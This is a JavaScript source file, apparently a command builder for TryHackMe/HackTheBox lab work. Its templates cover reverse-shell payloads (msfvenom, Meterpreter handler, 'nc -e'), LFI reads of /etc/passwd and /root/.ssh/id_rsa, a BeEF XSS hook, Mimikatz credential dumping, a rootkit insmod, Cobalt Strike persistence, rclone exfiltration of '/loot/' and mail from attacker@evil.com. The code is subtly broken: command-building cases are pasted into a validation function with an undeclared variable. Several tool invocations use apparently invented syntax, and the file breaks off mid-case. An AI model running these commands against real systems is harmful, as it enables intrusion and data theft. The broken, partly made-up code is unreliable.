/**
 * Recon / exploit tool builders for THM & HTB bounty workspaces.
 * Commands are built for a Linux attacker box (Kali) unless noted.
 * Incompatible options are normalized so they cannot be selected together.
 */
(function () {
    const IP_RE = /^(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)$|^[\da-fA-F:]+$/;
    const DOMAIN_RE = /^(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+[a-z0-9]{2,}$/i;

    const STORAGE_PREFIX = 'reconToolConfig_';
    const WL_DNS = '/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt';
    const WL_DNS_NAME = '/usr/share/seclists/Discovery/DNS/namelist.txt';
    const WL_USERS = '/usr/share/seclists/Usernames/Names/names.txt';
    const WL_PASS = '/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-100.txt';
    const WL_DIRS = '/usr/share/seclists/Discovery/Web-Content/common.txt';

    /**
     * phase: which kill-chain toolbox shows the tool
     * category: UI grouping inside that toolbox
     * shell: attacker OS expected for the built command
     */
    const TOOL_META = {
        nmap: { label: 'Nmap', iconUrl: 'https://api.iconify.design/mdi/radar.svg?color=%2360a5fa', tabLabel: 'Nmap Scan', accent: 'blue', targetType: 'ip', needsVpn: true, phase: 'recon', category: 'Network', shell: 'linux' },
        dig: { label: 'dig', iconUrl: 'https://api.iconify.design/mdi/dns.svg?color=%2322d3ee', tabLabel: 'DNS dig', accent: 'cyan', targetType: 'domain', needsVpn: true, phase: 'recon', category: 'DNS', shell: 'linux' },
        dnsenum: { label: 'dnsenum', iconUrl: 'https://api.iconify.design/mdi/dns.svg?color=%2322d3ee', tabLabel: 'dnsenum', accent: 'cyan', targetType: 'domain', needsVpn: true, phase: 'recon', category: 'DNS', shell: 'linux' },
        dnsrecon: { label: 'dnsrecon', iconUrl: 'https://api.iconify.design/mdi/dns.svg?color=%2322d3ee', tabLabel: 'dnsrecon', accent: 'cyan', targetType: 'domain', needsVpn: true, phase: 'recon', category: 'DNS', shell: 'linux' },
        subfinder: { label: 'subfinder', iconUrl: 'https://api.iconify.design/mdi/map-search.svg?color=%232dd4bf', tabLabel: 'subfinder', accent: 'teal', targetType: 'domain', needsVpn: false, phase: 'recon', category: 'DNS', shell: 'linux' },
        amass: { label: 'Amass', iconUrl: 'https://api.iconify.design/mdi/map-search.svg?color=%232dd4bf', tabLabel: 'Amass', accent: 'teal', targetType: 'domain', needsVpn: false, phase: 'recon', category: 'DNS', shell: 'linux' },
        sublist3r: { label: 'Sublist3r', iconUrl: 'https://api.iconify.design/mdi/map-search.svg?color=%232dd4bf', tabLabel: 'Sublist3r', accent: 'teal', targetType: 'domain', needsVpn: false, phase: 'recon', category: 'DNS', shell: 'linux' },
        hosts: { label: '/etc/hosts', iconUrl: 'https://api.iconify.design/mdi/file-document.svg?color=%2394a3b8', tabLabel: 'hosts', accent: 'slate', targetType: 'any', needsVpn: false, phase: 'recon', category: 'DNS', shell: 'any' },

        ffuf: { label: 'ffuf', iconUrl: 'https://api.iconify.design/mdi/folder-search.svg?color=%23e879f9', tabLabel: 'ffuf', accent: 'pink', targetType: 'domain', needsVpn: true, phase: 'recon', category: 'Web', shell: 'linux' },
        curl: { label: 'curl', iconUrl: 'https://api.iconify.design/simple-icons/curl.svg?color=%23facc15', tabLabel: 'curl', accent: 'amber', targetType: 'url', needsVpn: true, phase: 'recon', category: 'Web', shell: 'any' },
        burp: { label: 'Burp Suite', iconUrl: 'https://api.iconify.design/simple-icons/burpsuite.svg?color=%23fb923c', tabLabel: 'Burp Passive', accent: 'amber', targetType: 'url', needsVpn: false, phase: 'recon', category: 'Web', shell: 'any' },

        shodan: { label: 'Shodan', iconUrl: 'https://api.iconify.design/mdi/radar.svg?color=%23f87171', tabLabel: 'Shodan', accent: 'red', targetType: 'ip', needsVpn: false, phase: 'recon', category: 'OSINT', shell: 'any' },
        maltego: { label: 'Maltego', iconUrl: 'https://api.iconify.design/mdi/graph.svg?color=%23fb923c', tabLabel: 'Maltego', accent: 'orange', targetType: 'any', needsVpn: false, phase: 'recon', category: 'OSINT', shell: 'any' },
        theharvester: { label: 'theHarvester', iconUrl: 'https://api.iconify.design/mdi/tractor.svg?color=%234ade80', tabLabel: 'theHarvester', accent: 'green', targetType: 'domain', needsVpn: false, phase: 'recon', category: 'OSINT', shell: 'any' },
        whois: { label: 'WHOIS', iconUrl: 'https://api.iconify.design/mdi/card-account-details.svg?color=%2394a3b8', tabLabel: 'WHOIS', accent: 'slate', targetType: 'any', needsVpn: false, phase: 'recon', category: 'OSINT', shell: 'any' },
        censys: { label: 'Censys', iconUrl: 'https://api.iconify.design/mdi/shield-search.svg?color=%23c084fc', tabLabel: 'Censys', accent: 'purple', targetType: 'any', needsVpn: false, phase: 'recon', category: 'OSINT', shell: 'any' },

        // Weaponization
        msf: { label: 'Metasploit', iconUrl: 'https://api.iconify.design/mdi/sword-cross.svg?color=%23c084fc', tabLabel: 'msfconsole', accent: 'purple', targetType: 'ip', needsVpn: true, phase: 'weaponize', category: 'Framework', shell: 'any' },
        set: { label: 'SET', iconUrl: 'https://api.iconify.design/mdi/hook.svg?color=%23f87171', tabLabel: 'SET', accent: 'red', targetType: 'any', needsVpn: false, phase: 'weaponize', category: 'Social Eng', shell: 'any' },
        veil: { label: 'Veil', iconUrl: 'https://api.iconify.design/mdi/ghost.svg?color=%234ade80', tabLabel: 'Veil', accent: 'green', targetType: 'any', needsVpn: false, phase: 'weaponize', category: 'Payloads', shell: 'any' },
        msfvenom: { label: 'MSFvenom', iconUrl: 'https://api.iconify.design/mdi/bug-outline.svg?color=%2322d3ee', tabLabel: 'MSFvenom', accent: 'cyan', targetType: 'any', needsVpn: false, phase: 'weaponize', category: 'Payloads', shell: 'any' },
        cobaltstrike_weap: { label: 'Cobalt Strike', iconUrl: 'https://api.iconify.design/mdi/shield-sword.svg?color=%2394a3b8', tabLabel: 'Cobalt Strike', accent: 'slate', targetType: 'any', needsVpn: false, phase: 'weaponize', category: 'Framework', shell: 'any' },

        // Delivery
        gophish: { label: 'GoPhish', iconUrl: 'https://api.iconify.design/mdi/fish.svg?color=%2360a5fa', tabLabel: 'GoPhish', accent: 'blue', targetType: 'any', needsVpn: false, phase: 'delivery', category: 'Phishing', shell: 'any' },
        smtp_relay: { label: 'SMTP Relay', iconUrl: 'https://api.iconify.design/mdi/email-send.svg?color=%23fbbf24', tabLabel: 'SMTP', accent: 'amber', targetType: 'ip', needsVpn: false, phase: 'delivery', category: 'Email', shell: 'any' },
        mal_host: { label: 'Malicious Host', iconUrl: 'https://api.iconify.design/mdi/server-network-off.svg?color=%23f87171', tabLabel: 'Host', accent: 'red', targetType: 'any', needsVpn: false, phase: 'delivery', category: 'Web', shell: 'any' },

        // Exploitation
        beef: { label: 'BeEF', iconUrl: 'https://api.iconify.design/mdi/cow.svg?color=%23fb923c', tabLabel: 'BeEF', accent: 'orange', targetType: 'any', needsVpn: true, phase: 'exploit', category: 'Web', shell: 'any' },
        sqlmap: { label: 'sqlmap', iconUrl: 'https://api.iconify.design/mdi/database-search.svg?color=%2360a5fa', tabLabel: 'sqlmap', accent: 'blue', targetType: 'url', needsVpn: true, phase: 'exploit', category: 'Web', shell: 'any' },
        burp_active: { label: 'Burp (Active)', iconUrl: 'https://api.iconify.design/simple-icons/burpsuite.svg?color=%23fbbf24', tabLabel: 'Burp Active', accent: 'amber', targetType: 'url', needsVpn: true, phase: 'exploit', category: 'Web', shell: 'any' },
        lfi: { label: 'LFI', iconUrl: 'https://api.iconify.design/mdi/folder-key-network.svg?color=%23f87171', tabLabel: 'LFI', accent: 'red', targetType: 'url', needsVpn: true, phase: 'exploit', category: 'Web', shell: 'any' },
        impacket: { label: 'Impacket', iconUrl: 'https://api.iconify.design/mdi/toolbox.svg?color=%23fb923c', tabLabel: 'Impacket', accent: 'orange', targetType: 'ip', needsVpn: true, phase: 'exploit', category: 'Credentials', shell: 'any' },

        // Installation
        empire: { label: 'PS Empire', iconUrl: 'https://api.iconify.design/mdi/crown.svg?color=%2360a5fa', tabLabel: 'Empire', accent: 'blue', targetType: 'any', needsVpn: false, phase: 'install', category: 'Post', shell: 'any' },
        cobaltstrike_inst: { label: 'Cobalt Strike', iconUrl: 'https://api.iconify.design/mdi/shield-sword.svg?color=%2394a3b8', tabLabel: 'Cobalt Strike', accent: 'slate', targetType: 'any', needsVpn: false, phase: 'install', category: 'Framework', shell: 'any' },
        netcat: { label: 'Netcat', iconUrl: 'https://api.iconify.design/mdi/lan-connect.svg?color=%234ade80', tabLabel: 'nc', accent: 'green', targetType: 'any', needsVpn: false, phase: 'install', category: 'Connect', shell: 'any' },
        rootkit: { label: 'Rootkit', iconUrl: 'https://api.iconify.design/mdi/skull.svg?color=%23f87171', tabLabel: 'Rootkit', accent: 'red', targetType: 'any', needsVpn: false, phase: 'install', category: 'Malware', shell: 'any' },

        // C2
        cobaltstrike_c2: { label: 'Cobalt Strike', iconUrl: 'https://api.iconify.design/mdi/shield-sword.svg?color=%2394a3b8', tabLabel: 'Cobalt Strike', accent: 'slate', targetType: 'any', needsVpn: false, phase: 'c2', category: 'Framework', shell: 'any' },
        sliver: { label: 'Sliver', iconUrl: 'https://api.iconify.design/mdi/knife.svg?color=%232dd4bf', tabLabel: 'Sliver', accent: 'teal', targetType: 'any', needsVpn: false, phase: 'c2', category: 'Framework', shell: 'any' },
        meterpreter: { label: 'Meterpreter', iconUrl: 'https://api.iconify.design/mdi/console-network.svg?color=%23c084fc', tabLabel: 'Meterpreter', accent: 'purple', targetType: 'any', needsVpn: false, phase: 'c2', category: 'Payload', shell: 'any' },
        dnstunnel: { label: 'DNS Tunnel', iconUrl: 'https://api.iconify.design/mdi/tunnel.svg?color=%2322d3ee', tabLabel: 'DNS Tunnel', accent: 'cyan', targetType: 'any', needsVpn: false, phase: 'c2', category: 'Protocol', shell: 'any' },
        mythic: { label: 'Mythic', iconUrl: 'https://api.iconify.design/mdi/alien.svg?color=%23e879f9', tabLabel: 'Mythic', accent: 'pink', targetType: 'any', needsVpn: false, phase: 'c2', category: 'Framework', shell: 'any' },

        // Actions
        mimikatz: { label: 'Mimikatz', iconUrl: 'https://api.iconify.design/mdi/cat.svg?color=%23fbbf24', tabLabel: 'Mimikatz', accent: 'amber', targetType: 'any', needsVpn: false, phase: 'actions', category: 'Credentials', shell: 'any' },
        rclone: { label: 'Rclone', iconUrl: 'https://api.iconify.design/mdi/cloud-sync.svg?color=%2360a5fa', tabLabel: 'Rclone', accent: 'blue', targetType: 'any', needsVpn: false, phase: 'actions', category: 'Exfil', shell: 'any' },
        encrypt: { label: 'Encrypt Tool', iconUrl: 'https://api.iconify.design/mdi/lock-alert.svg?color=%23f87171', tabLabel: 'Encrypt', accent: 'red', targetType: 'any', needsVpn: false, phase: 'actions', category: 'Impact', shell: 'any' },
        linuxenum: { label: 'Linux Enum', iconUrl: 'https://api.iconify.design/mdi/linux.svg?color=%234ade80', tabLabel: 'Linux Enum', accent: 'green', targetType: 'any', needsVpn: false, phase: 'actions', category: 'Post', shell: 'any' },
    };

    const CATEGORY_ORDER = [
        'Network', 'DNS', 'Web', 'OSINT', 
        'Framework', 'Social Eng', 'Payloads', 
        'Phishing', 'Email', 
        'Credentials', 
        'Connect', 'Malware', 
        'Protocol', 
        'Exfil', 'Impact', 'Post'
    ];

    const PRESETS = {
        dig: {
            'records': { preset: 'records', mode: 'records', record: 'ANY', nameserver: '', axfr: false },
            'axfr-lab': { preset: 'axfr-lab', mode: 'axfr', record: 'AXFR', nameserver: '', axfr: true },
            'reverse': { preset: 'reverse', mode: 'reverse', record: 'PTR', nameserver: '', axfr: false },
        },
        dnsenum: {
            'quick': { preset: 'quick', mode: 'quick', wordlist: '', useTargetDns: true },
            'brute': { preset: 'brute', mode: 'brute', wordlist: WL_DNS, useTargetDns: true },
        },
        dnsrecon: {
            'std': { preset: 'std', mode: 'std', wordlist: '' },
            'brute': { preset: 'brute', mode: 'brute', wordlist: WL_DNS },
        },
        subfinder: {
            'passive': { preset: 'passive', silent: true, recursive: false },
        },
        amass: {
            'passive': { preset: 'passive', mode: 'passive' },
            'active': { preset: 'active', mode: 'active' },
        },
        sublist3r: {
            'basic': { preset: 'basic', bruteforce: false, threads: '10', ports: '' },
            'brute': { preset: 'brute', bruteforce: true, threads: '50', ports: '80,443' },
        },
        hosts: {
            'add-host': { preset: 'add-host', hostname: '' },
        },
        ffuf: {
            'vhost': { preset: 'vhost', mode: 'vhost', wordlist: WL_DNS_NAME, filterSize: '', matchCode: '', matchRegex: '', path: '/', filterCode: '' },
            'dirs': { preset: 'dirs', mode: 'dirs', wordlist: WL_DIRS, filterSize: '', matchCode: '200,301,302,403', matchRegex: '', path: '/FUZZ', filterCode: '' },
            'user-enum': { preset: 'user-enum', mode: 'user-enum', wordlist: WL_USERS, path: '/customers/signup', matchRegex: 'username already exists', filterCode: '', matchCode: '', filterSize: '' },
            'brute': { preset: 'brute', mode: 'brute', wordlist: WL_USERS, passlist: WL_PASS, path: '/customers/login', filterCode: '200', matchRegex: '', matchCode: '', filterSize: '' },
        },
        curl: {
            'headers': { preset: 'headers', mode: 'headers', path: '/', cookie: '', username: '', email: '', attackerEmail: '' },
            'cookie': { preset: 'cookie', mode: 'cookie', path: '/cookie-test', cookie: 'logged_in=true; admin=true', username: '', email: '', attackerEmail: '' },
            'reset-pollute': { preset: 'reset-pollute', mode: 'reset-pollute', path: '/customers/reset', cookie: '', username: 'robert', email: '', attackerEmail: '' },
        },
        shodan: {
            'host-lookup': { preset: 'host-lookup', mode: 'host', facets: 'ports,vulns,ssl', history: false },
            'domain-info': { preset: 'domain-info', mode: 'domain', facets: 'subdomains,dns', history: true },
            'search-exposed': { preset: 'search-exposed', mode: 'search', query: 'port:22,80,443', facets: 'basic', history: false },
        },
        maltego: {
            'domain-passive': { preset: 'domain-passive', entity: 'domain', transforms: 'dns,whois,email', depth: '1' },
            'ip-passive': { preset: 'ip-passive', entity: 'ip', transforms: 'reverse-dns,ports', depth: '1' },
            'person-osint': { preset: 'person-osint', entity: 'person', transforms: 'social,email', depth: '2' },
        },
        theharvester: {
            'quick': { preset: 'quick', sources: 'google,bing', limit: '100', dnsBrute: false, dnsLookup: true },
            'full': { preset: 'full', sources: 'google,bing,linkedin,dnsdumpster,duckduckgo', limit: '500', dnsBrute: true, dnsLookup: true },
            'email-hunt': { preset: 'email-hunt', sources: 'google,linkedin,hunter', limit: '250', dnsBrute: false, dnsLookup: true },
        },
        whois: {
            'domain': { preset: 'domain', mode: 'domain', followReferrals: true, showRaw: false },
            'ip': { preset: 'ip', mode: 'ip', followReferrals: false, showRaw: false },
            'asn': { preset: 'asn', mode: 'asn', followReferrals: false, showRaw: true },
        },
        censys: {
            'host': { preset: 'host', mode: 'host', fields: 'services,location', pages: '1' },
            'certificates': { preset: 'certificates', mode: 'certs', fields: 'names,issuer', pages: '1' },
            'search': { preset: 'search', mode: 'search', query: 'services.port:443', fields: 'basic', pages: '1' },
        },
        burp: {
            'scope-passive': { preset: 'scope-passive', mode: 'passive', includeSubdomains: true, crawl: false, audit: false },
            'spider-light': { preset: 'spider-light', mode: 'spider', includeSubdomains: true, crawl: true, audit: false },
            'passive-audit': { preset: 'passive-audit', mode: 'audit-passive', includeSubdomains: true, crawl: false, audit: true },
        },
        lfi: {
            'linux-passwd': { preset: 'linux-passwd', os: 'linux', param: 'file', path: '/etc/passwd', traversal: '' },
            'linux-ssh': { preset: 'linux-ssh', os: 'linux', param: 'file', path: '/root/.ssh/id_rsa', traversal: '../'.repeat(8) },
            'win-boot': { preset: 'win-boot', os: 'windows', param: 'file', path: 'C:\\boot.ini', traversal: '' },
        },
        msf: {
            'db-setup': { preset: 'db-setup', mode: 'db-setup', module: '', smbUser: '', smbPass: '', lhost: '', lport: '4444' },
            'http-version': { preset: 'http-version', mode: 'aux', module: 'auxiliary/scanner/http/http_version', smbUser: '', smbPass: '', lhost: '', lport: '4444', rport: '80' },
            'smb-login': { preset: 'smb-login', mode: 'aux', module: 'auxiliary/scanner/smb/smb_login', smbUser: 'penny', smbPass: '', lhost: '', lport: '4444', rport: '445' },
            'psexec': { preset: 'psexec', mode: 'psexec', module: 'exploit/windows/smb/psexec', smbUser: '', smbPass: '', lhost: '', lport: '4444', rport: '445' },
        },
        impacket: {
            'smbexec': { preset: 'smbexec', mode: 'smbexec', username: '', password: '' },
            'secretsdump': { preset: 'secretsdump', mode: 'secretsdump', username: '', password: '' },
            'psexec': { preset: 'psexec', mode: 'psexec', username: '', password: '' },
        },
        linuxenum: {
            'quick': { preset: 'quick', mode: 'quick' },
            'full': { preset: 'full', mode: 'full' },
            'linpeas': { preset: 'linpeas', mode: 'linpeas' },
        },
    };

    function defaultConfig(toolId) {
        const first = PRESETS[toolId] && Object.values(PRESETS[toolId])[0];
        const map = {
            dig: { ...(PRESETS.dig.records), targetOverride: '' },
            dnsenum: { ...(PRESETS.dnsenum.quick), targetOverride: '' },
            dnsrecon: { ...(PRESETS.dnsrecon.std), targetOverride: '' },
            subfinder: { ...(PRESETS.subfinder.passive), targetOverride: '' },
            amass: { ...(PRESETS.amass.passive), targetOverride: '' },
            sublist3r: { ...(PRESETS.sublist3r.basic), targetOverride: '' },
            hosts: { ...(PRESETS.hosts['add-host']), targetOverride: '' },
            ffuf: { ...(PRESETS.ffuf.vhost), vhostBase: '', targetOverride: '', passlist: WL_PASS },
            curl: { ...(PRESETS.curl.headers), targetOverride: '', port: '' },
            shodan: { ...PRESETS.shodan['host-lookup'], customQuery: '', targetOverride: '' },
            maltego: { ...PRESETS.maltego['domain-passive'], customEntity: '', targetOverride: '' },
            theharvester: { ...PRESETS.theharvester.quick, targetOverride: '' },
            whois: { ...PRESETS.whois.domain, targetOverride: '' },
            censys: { ...PRESETS.censys.host, customQuery: '', targetOverride: '' },
            burp: { ...PRESETS.burp['scope-passive'], scopeUrl: '', proxyPort: '8080', targetOverride: '' },
            lfi: { ...PRESETS.lfi['linux-passwd'], baseUrl: '', targetOverride: '' },
            msf: { ...PRESETS.msf['db-setup'], targetOverride: '' },
            impacket: { ...PRESETS.impacket.smbexec, targetOverride: '' },
            linuxenum: { ...PRESETS.linuxenum.quick },
        };
        return map[toolId] ? { ...map[toolId] } : (first ? { ...first } : {});
    }

    /** Clear options that cannot be combined. */
    function normalizeConfig(toolId, config) {
        const c = { ...defaultConfig(toolId), ...config };

        if (toolId === 'dig') {
            if (c.mode === 'axfr') {
                c.axfr = true;
                c.record = 'AXFR';
            } else if (c.mode === 'reverse') {
                c.axfr = false;
                c.record = 'PTR';
            } else {
                c.axfr = false;
                if (c.record === 'AXFR') c.record = 'ANY';
            }
        }

        if (toolId === 'amass') {
            // passive XOR active — never both flags
            if (c.mode === 'passive') c.active = false;
            else c.active = true;
        }

        if (toolId === 'dnsrecon') {
            if (c.mode !== 'brute') c.wordlist = '';
        }

        if (toolId === 'dnsenum') {
            if (c.mode === 'quick') c.wordlist = '';
            else if (!c.wordlist) c.wordlist = WL_DNS;
        }

        if (toolId === 'sublist3r') {
            if (!c.bruteforce) c.threads = c.threads || '10';
        }

        if (toolId === 'ffuf') {
            // Modes are exclusive; clear filters that fight each other
            if (c.mode === 'vhost') {
                c.path = c.path || '/';
                // matchCode + filterCode both set → prefer filterSize/match for vhost noise
                if (c.matchCode && c.filterCode) c.filterCode = '';
            }
            if (c.mode === 'dirs') {
                if (c.matchCode && c.filterCode) c.filterCode = '';
            }
            if (c.mode === 'user-enum') {
                c.filterCode = '';
                c.filterSize = '';
                if (!c.matchRegex) c.matchRegex = 'username already exists';
            }
            if (c.mode === 'brute') {
                c.matchRegex = '';
                c.matchCode = '';
                c.filterSize = '';
                if (!c.filterCode) c.filterCode = '200';
                if (!c.passlist) c.passlist = WL_PASS;
            }
            // Never allow -mc and -fc together (conflicting result sets)
            if (c.matchCode && c.filterCode) c.filterCode = '';
        }

        if (toolId === 'curl') {
            if (c.mode === 'headers') {
                c.cookie = '';
                c.username = '';
                c.attackerEmail = '';
            }
            if (c.mode === 'cookie') {
                c.username = '';
                c.email = '';
                c.attackerEmail = '';
            }
            if (c.mode === 'reset-pollute') {
                c.cookie = '';
            }
        }

        if (toolId === 'lfi') {
            if (c.os === 'windows') {
                if (String(c.path || '').startsWith('/')) c.path = 'C:\\boot.ini';
            } else {
                c.os = 'linux';
                if (/^[A-Za-z]:\\/.test(String(c.path || ''))) c.path = '/etc/passwd';
            }
        }

        if (toolId === 'msf') {
            if (c.mode === 'db-setup') {
                c.module = '';
                c.smbUser = '';
                c.smbPass = '';
            }
            if (c.mode === 'aux' && c.preset === 'http-version') {
                c.module = 'auxiliary/scanner/http/http_version';
            }
            if (c.mode === 'psexec') {
                c.module = 'exploit/windows/smb/psexec';
            }
        }

        if (toolId === 'theharvester') {
            // DNS brute is noisy; keep with full profile only by default — user can still toggle
        }

        if (toolId === 'burp') {
            if (c.mode === 'passive') { c.crawl = false; c.audit = false; }
            if (c.mode === 'spider') { c.crawl = true; c.audit = false; }
            if (c.mode === 'audit-passive') { c.crawl = false; c.audit = true; }
        }

        return c;
    }

    function loadConfig(toolId) {
        try {
            const saved = JSON.parse(localStorage.getItem(STORAGE_PREFIX + toolId) || '{}');
            return normalizeConfig(toolId, { ...defaultConfig(toolId), ...saved });
        } catch (_) {
            return defaultConfig(toolId);
        }
    }

    function saveConfig(toolId, config) {
        localStorage.setItem(STORAGE_PREFIX + toolId, JSON.stringify(normalizeConfig(toolId, config)));
    }

    function resolveTarget(toolId, targetIp, targetName, config) {
        const custom = String(config?.targetOverride || '').trim();
        if (custom) return custom;
        const name = String(targetName || '').trim();
        const ip = String(targetIp || '').trim();
        const meta = TOOL_META[toolId];
        if (meta?.targetType === 'ip') return ip;
        if (meta?.targetType === 'domain' && DOMAIN_RE.test(name)) return name.toLowerCase();
        if (meta?.targetType === 'url') {
            if (/^https?:\/\//i.test(name)) return name;
            if (DOMAIN_RE.test(name)) return `http://${name.toLowerCase()}`;
            if (IP_RE.test(ip)) return `http://${ip}`;
        }
        if (DOMAIN_RE.test(name)) return name.toLowerCase();
        return ip || name;
    }

    function resolveDomain(targetIp, targetName, config) {
        const custom = String(config?.targetOverride || '').trim();
        if (custom && DOMAIN_RE.test(custom)) return custom.toLowerCase();
        const name = String(targetName || '').trim();
        if (DOMAIN_RE.test(name)) return name.toLowerCase();
        if (custom) return custom;
        return name || '';
    }

    function httpBase(targetIp, targetName, config) {
        const override = String(config?.targetOverride || config?.baseUrl || '').trim();
        if (/^https?:\/\//i.test(override)) return override.replace(/\/$/, '');
        const name = String(targetName || '').trim();
        const ip = String(targetIp || '').trim();
        if (/^https?:\/\//i.test(name)) return name.replace(/\/$/, '');
        if (DOMAIN_RE.test(name)) return `http://${name.toLowerCase()}`;
        if (IP_RE.test(ip)) {
            const port = String(config?.port || '').trim();
            return port ? `http://${ip}:${port}` : `http://${ip}`;
        }
        return override.replace(/\/$/, '');
    }

    function toolsForPhase(phase) {
        return Object.keys(TOOL_META).filter(id => TOOL_META[id].phase === phase);
    }

    function groupToolsByCategory(toolIds) {
        const groups = {};
        for (const id of toolIds) {
            const cat = TOOL_META[id].category || 'Other';
            if (!groups[cat]) groups[cat] = [];
            groups[cat].push(id);
        }
        return CATEGORY_ORDER.filter(c => groups[c]?.length).map(c => ({ category: c, tools: groups[c] }));
    }

    function validate(toolId, config, targetIp, targetName) {
        const errors = [];
        const warnings = [];
        const c = normalizeConfig(toolId, config);
        const target = resolveTarget(toolId, targetIp, targetName, c);
        const domain = resolveDomain(targetIp, targetName, c);
        const ip = String(targetIp || '').trim();

        if (TOOL_META[toolId]?.shell === 'linux') {
            warnings.push('Run on Kali/Linux attacker shell (not PowerShell).');
        }
        if (TOOL_META[toolId]?.shell === 'linux-target') {
            warnings.push('Run inside a Linux target shell (after foothold) — not on your Windows host.');
        }

        switch (toolId) {
            case 'dig': {
                if (c.mode === 'reverse') {
                    if (!IP_RE.test(target) && !IP_RE.test(ip)) errors.push('Reverse dig needs a target IP.');
                } else if (!domain && !DOMAIN_RE.test(target)) {
                    errors.push('Set a domain on the workspace (e.g. box.htb / room.thm).');
                }
                if (c.mode === 'axfr' && !String(c.nameserver || ip).trim()) {
                    errors.push('AXFR needs a nameserver — set Nameserver or workspace IP (lab DNS).');
                }
                if (c.mode === 'axfr') warnings.push('AXFR against public DNS usually fails — use the lab DNS IP (@TARGET_IP).');
                break;
            }
            case 'dnsenum':
            case 'dnsrecon':
            case 'subfinder':
            case 'amass':
            case 'sublist3r': {
                if (!domain && !DOMAIN_RE.test(target)) errors.push('DNS tools need a domain (workspace name or override).');
                if (toolId === 'dnsenum' && c.useTargetDns && !ip) warnings.push('Lab mode: set workspace IP so --dnsserver points at the box.');
                if (toolId === 'amass' && c.mode === 'active') warnings.push('Active Amass can be noisy — prefer passive on shared labs.');
                break;
            }
            case 'hosts': {
                if (!ip) errors.push('Workspace IP required to build /etc/hosts entry.');
                if (!String(c.hostname || domain).trim()) errors.push('Enter a hostname (e.g. ftp.internal.domain.htb).');
                warnings.push('Requires sudo on the attacker machine.');
                break;
            }
            case 'ffuf': {
                const base = httpBase(targetIp, targetName, c);
                if (!base) errors.push('Set target IP/domain for ffuf URL.');
                if (c.mode === 'vhost' && !String(c.vhostBase || domain).trim()) {
                    errors.push('VHost mode needs a base domain (e.g. acmeitsupport.thm).');
                }
                if (!String(c.wordlist || '').trim()) errors.push('Wordlist path required.');
                if (c.mode === 'brute' && !String(c.passlist || '').trim()) errors.push('Brute mode needs a password wordlist.');
                if (c.matchCode && c.filterCode) errors.push('Do not use Match Code (-mc) and Filter Code (-fc) together.');
                warnings.push('Wordlists: prefer /usr/share/seclists/... on Kali.');
                break;
            }
            case 'curl': {
                if (!httpBase(targetIp, targetName, c)) errors.push('Set target IP or URL.');
                if (c.mode === 'reset-pollute' && !String(c.username || '').trim()) errors.push('Reset pollution needs a username.');
                break;
            }
            case 'lfi': {
                if (!httpBase(targetIp, targetName, c)) errors.push('Set base URL or target IP.');
                if (!String(c.param || '').trim()) errors.push('Parameter name required (e.g. file).');
                if (!String(c.path || '').trim()) errors.push('File path required.');
                if (c.os === 'windows') warnings.push('Windows LFI paths — only if the web app runs on Windows.');
                else warnings.push('Linux LFI paths — only if the web app runs on Linux.');
                break;
            }
            // --- NEW COMMANDS ---
            case 'msfvenom': {
                const payload = c.payload || 'windows/x64/meterpreter/reverse_tcp';
                const format = c.format || 'exe';
                const arch = c.arch || 'x64';
                const lhost = c.lhost || '10.10.10.10';
                const lport = c.lport || '4444';
                cmd = `msfvenom -p ${payload} LHOST=${lhost} LPORT=${lport} -a ${arch} -f ${format} -o payload.${format}`;
                break;
            }
            case 'set':
                cmd = `setoolkit --attack ${c.attack || 'web_attack'} --payload ${c.payload || 'credential_harvester'}`;
                break;
            case 'veil':
                cmd = `veil -t ${c.language || 'go'} -p ${c.payload || 'go/meterpreter/rev_tcp.py'} -o payload`;
                break;
            case 'cobaltstrike_weap':
                cmd = `cobaltstrike-generate --listener ${c.listener || 'http'} --format ${c.format || 'exe'}`;
                break;
            case 'empire':
                cmd = `empire --stager ${c.language || 'powershell'} --listener ${c.listener || 'http'}`;
                break;
            case 'gophish':
                cmd = `gophish-cli --template "${c.template || 'Office 365'}" --profile "${c.profile || 'SMTP Relay'}"`;
                break;
            case 'smtp_relay':
                cmd = `swaks --to victim@target.com --from attacker@evil.com --server ${c.target || target || '127.0.0.1'} --port ${c.port || '25'}`;
                break;
            case 'mal_host':
                cmd = `python3 -m http.server ${c.port || '80'} --directory ${c.dir || '/tmp'}`;
                break;
            case 'sqlmap':
                cmd = `sqlmap -u "${target}" --level=${c.level || 1} --risk=${c.risk || 1} --technique=${c.technique || 'BEUST'} ${c.dump ? '--dump' : ''} --batch`;
                break;
            case 'beef':
                cmd = `echo "<script src='${c.hookUrl || 'http://127.0.0.1:3000/hook.js'}'></script>" > xss_payload.txt`;
                break;
            case 'burp_active':
                cmd = `burp-rest-api --scan "${target}" --profile "${c.profile || 'Audit checks'}"`;
                break;
            case 'netcat':
                if (c.mode === 'listen') {
                    cmd = `nc -lvnp ${c.port || '4444'}`;
                } else {
                    cmd = `nc ${target} ${c.port || '4444'} ${c.execute ? '-e ' + c.execute : ''}`;
                }
                break;
            case 'rootkit':
                cmd = `insmod ${c.module || 'diamorphine'}.ko`;
                break;
            case 'cobaltstrike_inst':
                cmd = `sc create Beacon binPath= "C:\beacon.exe" start= auto`;
                break;
            case 'mimikatz':
                cmd = `mimikatz.exe "privilege::debug" "${c.module || 'sekurlsa::logonpasswords'}" "exit"`;
                break;
            case 'sliver':
                cmd = `sliver-server --generate ${c.protocol || 'mtls'} --os ${c.os || 'windows'} --save /tmp/`;
                break;
            case 'meterpreter':
                cmd = `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD ${c.type || 'windows/meterpreter/reverse_tcp'}; set LHOST 0.0.0.0; set LPORT 4444; exploit -j"`;
                break;
            case 'dnstunnel':
                cmd = `iodined -f -c -P secret 10.0.0.1 ${c.domain || 'tunnel.example.com'}`;
                break;
            case 'mythic':
                cmd = `mythic-cli --generate ${c.agent || 'apfell'} --os ${c.os || 'macos'}`;
                break;
            case 'cobaltstrike_c2':
                cmd = `./teamserver ${target || '<IP>'} password ${c.profile || 'amazon.profile'}`;
                break;
            case 'rclone':
                cmd = `rclone ${c.action || 'sync'} /loot/ ${c.remote || 'gdrive'}:loot/`;
                break;
            case 'encrypt':
                cmd = `gpg --symmetric --cipher-algo ${c.algo || 'AES256'} ${c.targetFile || 'loot.zip'}`;
                break;

            case 'msf': {
                if (c.mode !== 'db-setup' && !ip && !target) errors.push('Set target IP for Metasploit modules.');
